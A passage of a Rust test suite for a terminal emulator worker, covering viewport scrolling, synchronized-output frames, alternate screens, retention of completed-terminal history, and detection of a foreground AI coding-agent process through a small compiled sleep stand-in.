        let offset = read_anchored_viewport(worker, anchor, rows).scroll.offset;
        (offset, anchor.follows())
    };
    assert_eq!(go(&mut worker, &[Prompts(-1)]), (block * 2, false));
    // Presses between two frames each count.
    assert_eq!(go(&mut worker, &[Prompts(-1), Prompts(-1)]), (0, false));
    assert_eq!(go(&mut worker, &[Prompts(-1)]), (0, false), "the first");
    // Back and at once forward again is where it was, not the bottom.
    assert_eq!(go(&mut worker, &[Prompts(-1), Prompts(1)]), (0, false));
    assert_eq!(go(&mut worker, &[Prompts(1)]), (block, false));
    // So does the wheel, in the order it was turned.
    assert_eq!(
        go(&mut worker, &[Prompts(1), Lines(-3)]),
        (block * 2 - 3, false)
    );
    assert_eq!(
        go(&mut worker, &[Prompts(-1), Lines(-3), Prompts(-1)]),
        (0, false)
    );
    assert_eq!(go(&mut worker, &[Prompts(2)]), (block * 2, false));
    assert_eq!(
        go(&mut worker, &[Prompts(1)]),
        (maximum, true),
        "past the last is the bottom"
    );

    // The grid's own view is only lent, wherever it is.
    for own in [ScrollViewport::Bottom, ScrollViewport::Row(5)] {
        worker.terminal.scroll_viewport(own);
        let before = worker.terminal.scrollbar().unwrap().offset;
        let anchor =
            Arc::new(ViewportAnchor::for_scroll(None, Prompts(-1), maximum, None).unwrap());
        let shown = read_anchored_viewport(&mut worker, &anchor, rows);
        assert_eq!(shown.scroll.offset, block * 2);
        assert_eq!(worker.terminal.scrollbar().unwrap().offset, before);
    }
    worker.run();
}

#[test]
fn frozen_viewport_clamps_a_pending_relative_target_in_omitted_history() {
    let (mut worker, events) = capture_worker();
    let rows = 1;
    let (_, scroll) = pin_viewport_near_bottom(&mut worker, rows);
    let top = Arc::new(ViewportAnchor::at(0, scroll.max_offset()).unwrap());
    let live = read_anchored_viewport(&mut worker, &top, rows);
    assert_eq!(live.scroll.offset, 0);
    let pending = Arc::new(top.scroll_by(1, scroll.max_offset()).unwrap());

    let handle = finish_worker_with_archive_budget(worker, &events, 4096);
    assert!(scroll.total - handle.snapshot().scroll.total > 1);
    let frozen = handle
        .viewport_snapshot_admitted(Some(pending), Some(rows), true, false, || ())
        .unwrap();
    assert_eq!(frozen.scroll.offset, 0);
}

#[test]
fn frozen_viewport_keeps_the_row_shown_on_the_alternate_screen() {
    let (mut worker, events) = capture_worker();
    let rows = 1;
    let (_, scroll) = pin_viewport_near_bottom(&mut worker, rows);
    let screen_rows = worker.current_size.rows;
    let offset = u64::from(screen_rows) - 3;
    let pinned = Arc::new(ViewportAnchor::at(offset, scroll.max_offset()).unwrap());
    let primary = read_anchored_viewport(&mut worker, &pinned, rows);
    assert_eq!(primary.scroll.offset, offset);

    let alternate = (0..screen_rows)
        .map(|row| format!("alternate output row {row}"))
        .collect::<Vec<_>>()
        .join("\r\n");
    worker.process_output(format!("\x1b[?1049h{alternate}").into_bytes());
    let pending = Arc::new(ViewportAnchor::at(offset, u64::from(screen_rows) - 1).unwrap());
    let live = read_anchored_viewport(&mut worker, &pending, rows);
    assert!(live.scroll.alternate_screen);
    assert_eq!(live.scroll.offset, offset);

    let handle = finish_worker_with_archive_budget(worker, &events, 4096);
    let omitted = live.scroll.total - handle.snapshot().scroll.total;
    assert!(omitted > 0 && omitted < offset);
    for anchor in [pending, pinned] {
        let frozen = handle
            .viewport_snapshot_admitted(Some(anchor), Some(rows), true, false, || ())
            .unwrap();
        assert!(frozen.scroll.alternate_screen);
        assert_eq!(frozen.scroll.offset, offset - omitted);
        assert_eq!(frozen.lines[0].cells, live.lines[0].cells);
    }
}

#[test]
fn independent_viewport_reads_share_a_window_until_the_parser_changes() {
    let (mut worker, _) = capture_worker();
    let history = (0..65)
        .map(|row| format!("output row {row}\r\n"))
        .collect::<String>();
    worker.process_output(history.into_bytes());

    let lone = read_worker_viewport(&mut worker, None, 18, false);
    let again = read_worker_viewport(&mut worker, None, 18, false);
    assert_eq!(lone, again);
    assert!(!Arc::ptr_eq(&lone, &again));

    let first = read_worker_viewport(&mut worker, Some(3), 18, true);
    let repeated = read_worker_viewport(&mut worker, Some(3), 18, true);
    assert!(Arc::ptr_eq(&first, &repeated));

    let adjacent = read_worker_viewport(&mut worker, Some(7), 16, true);
    assert_eq!(adjacent.scroll.offset, 7);
    assert!(
        first.lines[4..]
            .iter()
            .zip(adjacent.lines.iter())
            .all(|(before, after)| Arc::ptr_eq(before, after))
    );
    let base = worker.published.snapshot.load_full();
    let independent = visual::capture_viewport(
        &worker.terminal,
        &base,
        Some(7),
        16,
        crate::terminal::TerminalMinimumContrast::default(),
    )
    .unwrap();
    assert_eq!(adjacent, independent);

    worker.published.acknowledge(worker.generation);
    assert!(!worker.handle_command(Command::ClearScrollback));
    let cleared = read_worker_viewport(&mut worker, Some(3), 18, true);
    let base = worker.published.snapshot.load_full();
    let independent = visual::capture_viewport(
        &worker.terminal,
        &base,
        Some(3),
        18,
        crate::terminal::TerminalMinimumContrast::default(),
    )
    .unwrap();
    assert!(cleared.scroll.total < first.scroll.total);
    assert_eq!(cleared, independent);
    assert!(!Arc::ptr_eq(&first.lines[0], &cleared.lines[0]));
    worker.run();
}

#[test]
fn scrolled_history_reuses_rows_across_output_and_refreshes_after_color_change_and_resize() {
    let (mut worker, _) = capture_worker();
    worker.process_output(
        (0..640)
            .map(|row| format!("\x1b[31moutput row {row:03}\x1b[0m\r\n"))
            .collect::<String>()
            .into_bytes(),
    );
    let offset = Some(100);
    let first = read_worker_viewport(&mut worker, offset, 24, false);
    assert!(first.scroll.max_offset() >= 600);
    worker.process_output(b"output continues\r\n".to_vec());
    let next = read_worker_viewport(&mut worker, offset, 24, false);
    assert!(next.generation > first.generation);
    assert!(next.scroll.total > first.scroll.total);
    assert!(
        first
            .lines
            .iter()
            .zip(next.lines.iter())
            .all(|(a, b)| Arc::ptr_eq(a, b))
    );

    worker.process_output(b"\x1b]4;1;#123456\x07".to_vec());
    let recolored = read_worker_viewport(&mut worker, offset, 24, false);
    assert_ne!(
        next.lines[0].cells[0].foreground,
        recolored.lines[0].cells[0].foreground
    );
    let resized_size = TerminalSize {
        columns: 40,
        rows: 20,
        cell_width_px: 9,
        cell_height_px: 18,
    };
    present(&worker);
    worker.resize(resized_size);
    let resized = read_worker_viewport(&mut worker, offset, 20, false);
    let base = worker.published.snapshot.load_full();
    assert_eq!(resized.columns, 40);
    assert!(resized.generation > recolored.generation);
    assert_eq!(
        resized,
        visual::capture_viewport(
            &worker.terminal,
            &base,
            offset,
            20,
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap()
    );

    // An in-band erase can replace every row at the same absolute offsets
    // before the next presentation ever sees the smaller scrollback.
    let replacement = (0..640)
        .map(|row| format!("replacement row {row:03}\r\n"))
        .collect::<String>();
    worker.process_output(format!("\x1b[3J{replacement}").into_bytes());
    let replaced = read_worker_viewport(&mut worker, offset, 20, false);
    let base = worker.published.snapshot.load_full();
    assert_eq!(replaced.scroll.offset, resized.scroll.offset);
    assert_ne!(replaced.lines, resized.lines);
    assert_eq!(
        replaced,
        visual::capture_viewport(
            &worker.terminal,
            &base,
            offset,
            20,
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap()
    );
    worker.run();
}

#[test]
fn refused_carry_keeps_an_independent_alternate_screen_viewport() {
    let (mut worker, _) = capture_worker();
    worker.process_output(b"primary\x1b[?1049halternate".to_vec());
    present(&worker);
    let alternate = read_worker_viewport(&mut worker, Some(0), 5, true);
    assert!(alternate.scroll.alternate_screen);

    carry_refusal(&mut worker).expect("there is no holder to detach into");
    // The covered screen is read from a copy, so this one was never left.
    let kept = read_worker_viewport(&mut worker, Some(0), 5, true);
    let uncached = read_worker_viewport(&mut worker, Some(0), 5, false);
    assert!(kept.scroll.alternate_screen);
    assert_eq!(kept.lines, alternate.lines);
    assert_eq!(kept, uncached);
    worker.run();
}

#[test]
fn independent_viewport_can_read_a_dirty_parser_without_ack_deadlock() {
    let (mut worker, _) = capture_worker();
    worker.process_output(b"first frame".to_vec());
    worker.publish_snapshot(true);
    worker.process_output(b"\rnew frame".to_vec());
    assert!(worker.capture_dirty);
    let (reply, receive) = crossbeam_channel::bounded(1);
    worker.handle_command(Command::ReadViewport {
        position: ViewportPosition::Absolute(Some(0)),
        rows: Some(10),
        share_rows: false,
        reply,
    });
    let capture = receive
        .recv_timeout(Duration::from_secs(1))
        .unwrap()
        .unwrap();
    assert_eq!(capture.generation, worker.generation);
    let text = capture.lines[0]
        .cells
        .iter()
        .map(|cell| cell.text.as_str())
        .collect::<String>();
    assert!(text.starts_with("new frame"));
    worker.run();
}

#[test]
fn independent_viewport_waits_for_the_complete_synchronized_frame() {
    let (mut worker, _) = capture_worker();
    worker.process_output(b"old frame".to_vec());
    worker.publish_snapshot(true);
    present(&worker);
    worker.process_output(b"\x1b[?2026h\x1b[H\x1b[2Jpartial".to_vec());
    let (reply, receive) = crossbeam_channel::bounded(1);
    worker.handle_command(Command::ReadViewport {
        position: ViewportPosition::Absolute(Some(0)),
        rows: Some(10),
        share_rows: false,
        reply,
    });
    assert!(receive.try_recv().is_err());
    worker.process_output(b" frame\x1b[?2026l".to_vec());
    let capture = receive
        .recv_timeout(Duration::from_secs(1))
        .unwrap()
        .unwrap();
    assert_eq!(capture.generation, worker.generation);
    let text = capture.lines[0]
        .cells
        .iter()
        .map(|cell| cell.text.as_str())
        .collect::<String>();
    assert!(text.starts_with("partial frame"));
    worker.run();
}

/// A snapshot is admitted only while its read is queued, so the read a
/// redraw asked for can still be waiting inside a synchronized update when
/// a handoff reaches this worker. `handoff` sends the handoff command and
/// returns its error, if any.
fn assert_waiting_read_settled_by(handoff: impl FnOnce(&mut Worker) -> Option<String>) {
    let (mut worker, _) = capture_worker();
    worker.process_output(b"old frame".to_vec());
    worker.publish_snapshot(true);
    present(&worker);
    worker.process_output(b"\x1b[?2026h\x1b[H\x1b[2Jpartial".to_vec());
    let (read, answer) = crossbeam_channel::bounded(1);
    worker.handle_command(Command::ReadViewport {
        position: ViewportPosition::Absolute(Some(0)),
        rows: Some(10),
        share_rows: false,
        reply: read,
    });
    assert!(answer.try_recv().is_err(), "the read did not wait");

    let error = handoff(&mut worker);
    let capture = answer
        .recv_timeout(Duration::from_secs(1))
        .expect("the waiting read was left unanswered")
        .unwrap();
    let text = capture.lines[0]
        .cells
        .iter()
        .map(|cell| cell.text.as_str())
        .collect::<String>();
    assert!(text.starts_with("partial"), "{text:?}");
    if let Some(error) = error {
        assert!(
            !error.contains("still pending"),
            "a viewport read held back the handoff: {error}"
        );
    }
    worker.run();
}

#[test]
fn a_viewport_read_waiting_for_a_synchronized_frame_does_not_hold_back_upgrade_preparation() {
    assert_waiting_read_settled_by(|worker| {
        let (reply, prepared) = crossbeam_channel::bounded(1);
        worker.handle_command(Command::PrepareUpgrade(reply));
        prepared
            .recv_timeout(Duration::from_secs(5))
            .unwrap()
            .err()
            .map(|error| error.to_string())
    });
}

#[test]
fn a_viewport_read_waiting_for_a_synchronized_frame_does_not_hold_back_a_carry() {
    // This worker has no holder to detach into, so the carry still fails,
    // but only after its drain checks have passed.
    assert_waiting_read_settled_by(|worker| {
        let (reply, carried) = crossbeam_channel::bounded(1);
        worker.handle_command(Command::Carry {
            socket: PathBuf::from("/nonexistent/carry.sock"),
            reply,
        });
        carried.recv_timeout(Duration::from_secs(5)).unwrap().err()
    });
}

#[test]
fn synchronized_update_left_open_is_released_after_its_timeout() {
    let (mut worker, _) = capture_worker();
    worker.publish_snapshot(true);
    present(&worker);
    let before = worker.generation;

    worker.process_output(b"\x1b[?2026hstuck".to_vec());
    assert_eq!(worker.generation, before);
    let release = worker.synchronized_release_after().unwrap();
    assert!(release <= SYNCHRONIZED_OUTPUT_TIMEOUT);

    worker.synchronized_since = Some(std::time::Instant::now() - SYNCHRONIZED_OUTPUT_TIMEOUT);
    // A lapsed hold needs no timer, even while the grid is still dirty.
    assert_eq!(worker.synchronized_release_after(), None);
    worker.capture_if_ready();
    assert_eq!(worker.generation, before + 1);
    assert_eq!(published_row(&worker, 0), "stuck");
    assert_eq!(worker.synchronized_release_after(), None);
    worker.run();
}

#[test]
fn an_update_restarted_while_credit_is_owed_gets_its_own_hold() {
    let (mut worker, _) = capture_worker();
    worker.publish_snapshot(true);
    present(&worker);
    worker.process_output(b"old".to_vec());
    let published = worker.generation;
    assert_eq!(published_row(&worker, 0), "old");

    // The consumer still owes credit for that frame while an update runs
    // long enough that its own hold would have lapsed.
    worker.process_output(b"\x1b[?2026hhalf".to_vec());
    worker.synchronized_since = Some(std::time::Instant::now() - SYNCHRONIZED_OUTPUT_TIMEOUT);
    // One read ends it and begins the next; no capture sees the gap.
    worker.process_output(b" done\x1b[?2026l\x1b[?2026hnext".to_vec());
    present(&worker);
    worker.capture_if_ready();
    assert_eq!(
        worker.generation, published,
        "the next update's half-drawn frame was published"
    );
    assert_eq!(published_row(&worker, 0), "old");

    worker.process_output(b" frame\x1b[?2026l".to_vec());
    assert_eq!(worker.generation, published + 1);
    assert_eq!(published_row(&worker, 0), "oldhalf donenext frame");
    worker.run();
}

#[test]
fn a_revealed_card_gives_the_update_in_progress_a_full_hold() {
    let (mut worker, _) = capture_worker();
    worker.publish_snapshot(true);
    present(&worker);
    worker.process_output(b"\x1b[?2026hhalf".to_vec());
    // An update seen long ago, before the card went away.
    worker.synchronized_since = Some(std::time::Instant::now() - SYNCHRONIZED_OUTPUT_TIMEOUT);
    worker.handle_command(Command::Hide);
    let before = worker.generation;

    worker.handle_command(Command::Reveal);
    assert_eq!(worker.generation, before, "a half-drawn frame was revealed");
    worker.process_output(b" done\x1b[?2026l".to_vec());
    assert_eq!(published_row(&worker, 0), "half done");
    worker.run();
}

/// A reveal shows the terminal before its capture is published, and an
/// update in progress holds that capture back. A read that asked to see
/// the terminal meanwhile must show what arrived while it was hidden, not
/// the screen from before (#2521).
#[test]
fn a_read_during_a_reveal_shows_output_from_while_hidden() {
    let (mut worker, _) = capture_worker();
    worker.process_output(b"before".to_vec());
    worker.publish_snapshot(true);
    present(&worker);
    worker.handle_command(Command::Hide);
    worker.process_output(b"\r\nwhile hidden\x1b[?2026h".to_vec());
    worker.handle_command(Command::Reveal);
    assert!(worker.published.visible.load(Ordering::Acquire));
    assert_eq!(published_row(&worker, 1), "", "the reveal was not held");

    let (commands, pending) = command_channel(1);
    let published = Arc::clone(&worker.published);
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events: crossbeam_channel::never(),
            worker: joins::JoinOwner::empty(Arc::clone(&published)),
            published,
        }),
    };
    let read = std::thread::spawn(move || handle.viewport_snapshot(None, None, true));
    let command = pending
        .recv_timeout(Duration::from_secs(5))
        .expect("the read was answered with the screen from before");
    worker.handle_command(command);
    worker.process_output(b"\x1b[?2026l".to_vec());
    let screen = read.join().unwrap().unwrap();
    let row = screen.lines[1]
        .cells
        .iter()
        .map(|cell| cell.text.as_str())
        .collect::<String>();
    assert_eq!(row.trim_end(), "while hidden");
    worker.run();
}

fn completed_without_history(hibernated: bool) -> (TerminalHandle, Receiver<TerminalEvent>) {
    let (mut worker, events) = capture_worker();
    worker.process_output(b"before".to_vec());
    worker.publish_snapshot(true);
    present(&worker);
    worker.handle_command(if hibernated {
        Command::Hibernate
    } else {
        Command::Hide
    });
    worker.process_output(b"\r\nfinished while away".to_vec());
    let handle = finish_worker_with_archive_budget(worker, &events, 0);
    assert!(matches!(
        &*handle.inner.published.archive.lock().unwrap(),
        ArchivePhase::Frozen {
            history: Err(_),
            ..
        }
    ));
    (handle, events)
}

fn finish_worker_with_archive_budget(
    mut worker: Worker,
    events: &Receiver<TerminalEvent>,
    budget: usize,
) -> TerminalHandle {
    let published = Arc::clone(&worker.published);
    // Observe natural PTY EOF and child exit, rather than shutting down
    // through the command channel. Fault only the archive byte budget.
    let (commands, receiver) = command_channel(8);
    worker.commands = receiver;
    archive::with_capture_budget(budget, || worker.run());
    assert!(published.completed.load(Ordering::Acquire));
    TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events: events.clone(),
            worker: joins::JoinOwner::empty(Arc::clone(&published)),
            published,
        }),
    }
}

#[test]
fn completed_without_history_retains_output_produced_while_away() {
    for hibernated in [false, true] {
        let (handle, events) = completed_without_history(hibernated);
        let screen = handle.snapshot();
        assert!(!screen.detached);
        assert!(screen.lines.iter().any(|row| {
            row.cells
                .iter()
                .map(|cell| cell.text.as_str())
                .collect::<String>()
                .contains("finished while away")
        }));
        assert_eq!(
            events
                .try_iter()
                .filter(|event| matches!(
                    event,
                    TerminalEvent::Error {
                        operation: "retain completed terminal history",
                        ..
                    }
                ))
                .count(),
            1
        );
    }
}

#[test]
fn completed_without_history_answers_copy_with_the_retention_failure() {
    let (handle, events) = completed_without_history(false);
    let initial_events: Vec<_> = events.try_iter().collect();
    let message = initial_events
        .into_iter()
        .find_map(|event| match event {
            TerminalEvent::Error {
                operation: "retain completed terminal history",
                message,
            } => Some(message),
            _ => None,
        })
        .expect("the original retention failure");
    let request = uuid::Uuid::new_v4();
    handle
        .copy_selection(request, UNAVAILABLE_COPY_RANGE)
        .unwrap();
    assert_eq!(
        events.recv_timeout(Duration::from_secs(1)).unwrap(),
        TerminalEvent::ClipboardText {
            request,
            result: Err(message),
        }
    );
}

#[test]
fn completed_without_history_visibility_commands_do_not_repeat_the_loss() {
    for hibernated in [false, true] {
        let (handle, events) = completed_without_history(hibernated);
        let _: Vec<_> = events.try_iter().collect();
        for _ in 0..3 {
            handle.hide().unwrap();
            handle.hibernate().unwrap();
            handle.reveal().unwrap();
            handle.restore(false).unwrap();
            handle.restore(true).unwrap();
            handle.focus(false).unwrap();
            handle.focus(true).unwrap();
            assert!(
                events
                    .try_iter()
                    .all(|event| !matches!(event, TerminalEvent::Error { .. }))
            );
        }
    }
}

#[test]
fn completed_without_history_presentation_refresh_does_not_repeat_loss() {
    for hibernated in [false, true] {
        let (handle, events) = completed_without_history(hibernated);
        let _: Vec<_> = events.try_iter().collect();
        for _ in 0..3 {
            // HostState refreshes focus and the size owner's saved size
            // when revealing/focusing a completed terminal.
            handle.set_host_visibility(super::super::ipc::TerminalVisibility::Visible);
            handle.focus(true).unwrap();
            handle
                .resize(TerminalSize {
                    columns: 80,
                    rows: 24,
                    cell_width_px: 8,
                    cell_height_px: 16,
                })
                .unwrap();
            handle
                .set_theme(
                    TerminalTheme::Light,
                    crate::terminal::TerminalMinimumContrast::default(),
                )
                .unwrap();
            handle.scroll_to_top().unwrap();
            handle.clear_scrollback().unwrap();
            assert!(
                events
                    .try_iter()
                    .all(|event| !matches!(event, TerminalEvent::Error { .. }))
            );
        }
    }
}

#[test]
fn completed_without_history_answers_repeated_viewport_reads() {
    for hibernated in [false, true] {
        let (handle, events) = completed_without_history(hibernated);
        let _: Vec<_> = events.try_iter().collect();
        handle.set_host_visibility(super::super::ipc::TerminalVisibility::Visible);
        for _ in 0..3 {
            let screen = handle.viewport_snapshot(Some(0), Some(1), true).unwrap();
            assert!(!screen.detached);
            assert!(screen.rows > 0);
            assert!(
                events
                    .try_iter()
                    .all(|event| !matches!(event, TerminalEvent::Error { .. }))
            );
        }
    }
}

/// Nothing is published after a terminal completes, so a terminal that
/// completed hidden, without history to replace its screen, is shown with
/// what it published: no trip to the archive, and no error for each read.
#[test]
fn a_shown_read_of_a_terminal_that_completed_hidden_shows_its_last_screen() {
    let fixture = RenderStreamFixture::new(|_| {});
    let published = &fixture.handle.inner.published;
    let mut screen = RenderSnapshot::empty();
    screen.generation = 1;
    screen.rows = 1;
    published.publish(Arc::new(screen));
    published.stop_presenting();
    published.freeze(
        Err("The completed terminal view is unavailable".into()),
        Arc::clone(&fixture.events),
    );
    fixture
        .handle
        .set_host_visibility(super::super::ipc::TerminalVisibility::Visible);

    let read = fixture.handle.viewport_snapshot(None, None, true).unwrap();
    assert_eq!(read.generation, 1);
    assert!(
        fixture.handle.events().try_recv().is_err(),
        "the read went to an archive without history"
    );
}

#[test]
fn a_resize_shows_its_reflow_at_once_and_holds_the_repaint_it_prompts() {
    let (mut worker, _) = capture_worker();
    worker.publish_snapshot(true);
    present(&worker);
    let before = worker.generation;
    worker.process_output(b"\x1b[?2026hpending".to_vec());
    assert_eq!(worker.generation, before);

    // The parser ends an update on resize, as Ghostty does, so the new
    // size is never held back behind the old one's frame.
    worker.resize(TerminalSize {
        columns: 40,
        rows: 10,
        cell_width_px: 8,
        cell_height_px: 16,
    });
    assert_eq!(worker.generation, before + 1);
    assert_eq!(worker.published.snapshot.load().columns, 40);
    present(&worker);

    // The child answers SIGWINCH by clearing and repainting inside a new
    // update; only the repainted frame is published.
    worker.process_output(b"\x1b[?2026h\x1b[H\x1b[2J".to_vec());
    assert_eq!(worker.generation, before + 1);
    worker.process_output(b"repainted\x1b[?2026l".to_vec());
    assert_eq!(worker.generation, before + 2);
    assert_eq!(published_row(&worker, 0), "repainted");
    worker.run();
}

#[test]
fn exit_publishes_a_final_grid_left_inside_an_update() {
    let (mut worker, _) = capture_worker();
    worker.publish_snapshot(true);
    present(&worker);
    worker.process_output(b"\x1b[?2026hlast words".to_vec());
    let published = Arc::clone(&worker.published);
    // Keep the command channel connected so child EOF, not client
    // teardown, ends the worker loop.
    let (_commands, receiver) = command_channel(1);
    worker.commands = receiver;
    worker.run();
    assert_eq!(
        published.snapshot.load().lines[0]
            .cells
            .iter()
            .take(10)
            .map(|cell| cell.text.as_str())
            .collect::<String>(),
        "last words"
    );
}

#[test]
fn a_withheld_update_wakes_the_worker_after_the_child_exits() {
    let (_command_tx, command_rx) = command_channel(1);
    let (_pty_tx, pty_rx) = crossbeam_channel::bounded::<PtyMessage>(1);
    let (_child_exit_tx, child_exit_rx) = crossbeam_channel::bounded(1);
    assert!(matches!(
        wait_for_worker_event(
            &command_rx,
            &pty_rx,
            &child_exit_rx,
            &crossbeam_channel::never(),
            true,
            false,
            FOREGROUND_POLL_MAX,
            Some(Duration::from_millis(1)),
        ),
        WorkerEvent::Timer
    ));
}

#[test]
fn eof_preserves_final_grid_without_outstanding_consumer_credit() {
    let (mut worker, _) = capture_worker();
    worker.publish_snapshot(true);
    worker.process_output(b"final".to_vec());
    let published = Arc::clone(&worker.published);
    // Keep the command channel connected so child EOF, not client teardown,
    // ends the worker loop.
    let (_commands, receiver) = command_channel(1);
    worker.commands = receiver;
    worker.run();
    assert_eq!(
        published.snapshot.load().lines[0]
            .cells
            .iter()
            .take(5)
            .map(|cell| cell.text.as_str())
            .collect::<String>(),
        "final"
    );
}

#[test]
fn hidden_eof_preserves_final_contents_without_visual_wakes() {
    let (mut worker, _) = capture_worker();
    worker.set_hidden();
    worker.process_output(b"hidden".to_vec());
    assert_eq!(worker.generation, 0);
    let published = Arc::clone(&worker.published);
    let (_commands, receiver) = command_channel(1);
    worker.commands = receiver;
    worker.run();
    assert_eq!(published.announced_generation.load(Ordering::Acquire), 0);
    assert_eq!(
        published.snapshot.load().lines[0]
            .cells
            .iter()
            .take(6)
            .map(|cell| cell.text.as_str())
            .collect::<String>(),
        "hidden"
    );
}

#[test]
fn agent_process_edges_wake_even_when_the_activity_scalar_is_unchanged() {
    let (mut worker, events) = capture_worker();
    let wakes = Arc::new(AtomicUsize::new(0));
    let observed = Arc::clone(&wakes);
    assert!(
        worker
            .published
            .agent_observer
            .set(Arc::new(move || {
                observed.fetch_add(1, Ordering::AcqRel);
            }))
            .is_ok()
    );
    let mut process = AgentProcess {
        pid: 1,
        start: 2,
        provider: crate::agent::Provider::Claude,
        launch: worker.launch.clone(),
        recovery: worker.launch.clone(),
    };
    worker.adopt_agent_process(Some(process.clone()));
    worker.adopt_agent_process(Some(process.clone()));
    assert_eq!(wakes.load(Ordering::Acquire), 1);
    process.start += 1;
    worker.adopt_agent_process(Some(process.clone()));
    assert_eq!(wakes.load(Ordering::Acquire), 2);
    assert_eq!(
        *worker.published.agent_process.lock().unwrap(),
        Some(process.clone())
    );
    assert_eq!(
        events
            .try_iter()
            .filter(|event| matches!(event, TerminalEvent::AgentActivityChanged(_)))
            .count(),
        1,
        "replacing Unknown with Unknown wakes discovery, not subscribers"
    );
    worker.published.set_agent_activity(None);
    worker.published.set_agent_activity(None);
    assert_eq!(
        events
            .try_iter()
            .filter(|event| matches!(event, TerminalEvent::AgentActivityChanged(None)))
            .count(),
        1,
        "owner timeout clears are pushed exactly once"
    );
    worker.set_conversation_title(Some("Same conversation".into()));
    worker.set_conversation_title(Some("Same conversation".into()));
    assert_eq!(
        events
            .try_iter()
            .filter(|event| matches!(event, TerminalEvent::ConversationTitleChanged(_)))
            .count(),
        1
    );
    worker.adopt_agent_process(None);
    assert_eq!(wakes.load(Ordering::Acquire), 3);
    assert!(worker.published.agent_process.lock().unwrap().is_none());
    // The name outlives a moment without its agent, and goes with the next.
    let names = |events: &Receiver<TerminalEvent>| {
        events
            .try_iter()
            .filter_map(|event| match event {
                TerminalEvent::ConversationTitleChanged(title) => Some(title),
                _ => None,
            })
            .collect::<Vec<_>>()
    };
    worker.adopt_agent_process(Some(process.clone()));
    assert!(names(&events).is_empty());
    process.start += 1;
    worker.adopt_agent_process(Some(process));
    assert_eq!(names(&events), [""]);
    worker.run();
}

/// Whoever hears that an agent arrived reads its process at once, to tell
/// later whether it exited or only left the foreground.
#[test]
fn an_agents_process_is_published_before_its_activity() {
    let (mut worker, _events) = capture_worker();
    let published = Arc::clone(&worker.published);
    let (held, holds) = crossbeam_channel::bounded(1);
    let reader = std::thread::spawn(move || {
        // No event leaves the worker while this is held.
        let _observer = published.event_observer.lock().unwrap();
        held.send(()).unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(5);
        while published.agent_process.lock().unwrap().is_none() {
            if std::time::Instant::now() > deadline {
                return false;
            }
            std::thread::sleep(Duration::from_millis(5));
        }
        true
    });
    holds.recv().unwrap();
    worker.adopt_agent_process(Some(AgentProcess {
        pid: 1,
        start: 2,
        provider: crate::agent::Provider::Claude,
        launch: worker.launch.clone(),
        recovery: worker.launch.clone(),
    }));
    assert!(reader.join().unwrap());
    worker.run();
}

#[test]
fn foreground_sampling_discovers_shell_exec_without_a_process_group_change() {
    let directory = tempdir().unwrap();
    let executable = directory.path().join("claude");
    agent_sleep_fixture(&executable);
    let (mut worker, _) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), "read line; exec \"$AGENT\" 10".into()],
        working_directory: directory.path().into(),
        environment: BTreeMap::from([("AGENT".into(), executable.to_str().unwrap().into())]),
    });
    worker.observe_foreground();
    let original_group = worker.foreground_group();
    assert!(original_group.is_some());
    assert!(worker.agent_process.is_none());
    worker.write_pty(b"start\n", "fixture input");
    let deadline = std::time::Instant::now() + Duration::from_secs(3);
    while worker.agent_process.is_none() {
        worker.observe_foreground();
        assert!(
            std::time::Instant::now() < deadline,
            "unchanged foreground group hid shell exec; {}",
            foreground_evidence(&worker)
        );
        std::thread::sleep(Duration::from_millis(5));
    }
    assert_eq!(worker.foreground_group(), original_group);
    assert_eq!(
        worker.agent_process.as_ref().unwrap().provider,
        crate::agent::Provider::Claude
    );
    assert!(worker.published.agent_process.lock().unwrap().is_some());
    worker.run();
}

/// A program that writes its title over its arguments, where Darwin reads them
/// from, no longer shows which conversation or options it was started with. It
/// is neither an agent nor some other program, but unknown.
#[cfg(target_os = "macos")]
#[test]
fn an_agent_that_renames_its_process_is_unknown() {
    use crate::model::agent_recovery::observed_program;

    let directory = tempdir().unwrap();
    let executable = directory.path().join("claude");
    agent_sleep_fixture(&executable);
    let (mut worker, _) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: executable.to_str().unwrap().into(),
        arguments: vec!["10".into(), "rename".into()],
        working_directory: directory.path().into(),
        environment: BTreeMap::new(),
    });
    let deadline = Instant::now() + Duration::from_secs(3);
    let group = loop {
        let renamed = worker.foreground_group().filter(|group| {
            crate::process::inspect::arguments(group.unsigned_abs())
                .is_ok_and(|read| read.arguments.first().is_some_and(|name| name == b"claude"))
        });
        if let Some(group) = renamed {
            break group;
        }
        assert!(
            Instant::now() < deadline,
            "the agent never renamed itself; {}",
            foreground_evidence(&worker)
        );
        thread::sleep(Duration::from_millis(1));
    };
    let start = crate::process::table::record(group).unwrap().start.unwrap();
    assert_eq!(observed_program(group, start), None);
    assert!(worker.observe_agent_process().is_none());
    worker.run();
}

#[cfg(target_os = "linux")]
fn agent_sleep_fixture(path: &std::path::Path) {
    symlink("/bin/sleep", path).unwrap();
}

#[cfg(target_os = "macos")]
fn agent_sleep_fixture(path: &std::path::Path) {
    // Darwin hides the environment of its own sleep, and kills a copy signed
    // here: system programs are arm64e, which only Apple may sign. Rust links
    // with the system compiler, so one is present to build a stand-in. Given
    // a second argument it renames itself `claude`, as Node does for
    // `process.title`: over its arguments, with NULs for the rest.
    const SOURCE: &str = r#"
#include <stdlib.h>
#include <string.h>
#include <time.h>
int main(int argc, char **argv) {
    double seconds = argc > 1 ? atof(argv[1]) : 0;
    struct timespec left = {(time_t)seconds, (long)((seconds - (time_t)seconds) * 1e9)};
    if (argc > 2) {
        char title[] = "claude";
        char *end = argv[argc - 1] + strlen(argv[argc - 1]);
        memset(argv[0], 0, end - argv[0]);
        memcpy(argv[0], title, sizeof title);
    }
    return nanosleep(&left, NULL);
}
"#;
    let source = tempfile::Builder::new().suffix(".c").tempfile().unwrap();
    fs::write(source.path(), SOURCE).unwrap();
    let result = std::process::Command::new("/usr/bin/cc")
        .arg("-o")
        .args([path, source.path()])
        .output()
        .unwrap();
    assert!(
        result.status.success(),
        "{}",
        String::from_utf8_lossy(&result.stderr)
    );
}

/// What the kernel says holds the terminal's foreground, for a test whose
/// agent was not recognized. It counts the environment rather than showing it.
fn foreground_evidence(worker: &Worker) -> String {
    let Some(group) = worker.foreground_group() else {
